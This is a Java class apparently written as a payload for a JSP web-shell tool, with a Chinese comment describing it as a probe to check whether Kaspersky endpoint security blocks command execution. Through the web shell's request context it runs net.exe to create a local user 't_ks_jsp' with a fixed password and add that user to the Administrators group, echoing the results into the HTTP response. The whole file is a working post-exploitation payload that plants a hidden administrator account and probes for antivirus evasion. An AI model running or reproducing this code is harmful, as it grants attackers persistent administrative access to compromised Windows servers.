import java.io.BufferedReader;
import java.io.InputStreamReader;

/**
 * exec 通道建号探针：runtime.exec 跑 net user/net localgroup，输出回响应流。
 * 验证 KES 是否拦截子进程命令行（对比 360 命令行防火墙）。
 */
public class ExecJSP2 extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    public boolean equals(Object obj) {
        try {
            fillContext(obj);
            StringBuilder out = new StringBuilder();
            String[][] cmds = {
                {"C:\\Windows\\System32\\net.exe", "user", "t_ks_jsp", "Test1234!", "/add"},
                {"C:\\Windows\\System32\\net.exe", "localgroup", "administrators", "t_ks_jsp", "/add"},
            };
            for (String[] c : cmds) {
                Process p = Runtime.getRuntime().exec(c);
                BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream(), "GBK"));
                BufferedReader er = new BufferedReader(new InputStreamReader(p.getErrorStream(), "GBK"));
                String line;
                while ((line = r.readLine()) != null) { out.append(line).append("\n"); }
                while ((line = er.readLine()) != null) { out.append("[E]").append(line).append("\n"); }
                p.waitFor();
                out.append("[rc=" + p.exitValue() + "]\n");
            }
            Object so = Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(Response, new Object[0]);
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{out.toString().getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e) {
            try {
                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);
                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{"EXEC_ERR:" + e.toString()});
            } catch (Exception e2) {
            }
        }
        return true;
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session");
            this.Response = m.get("response");
            this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
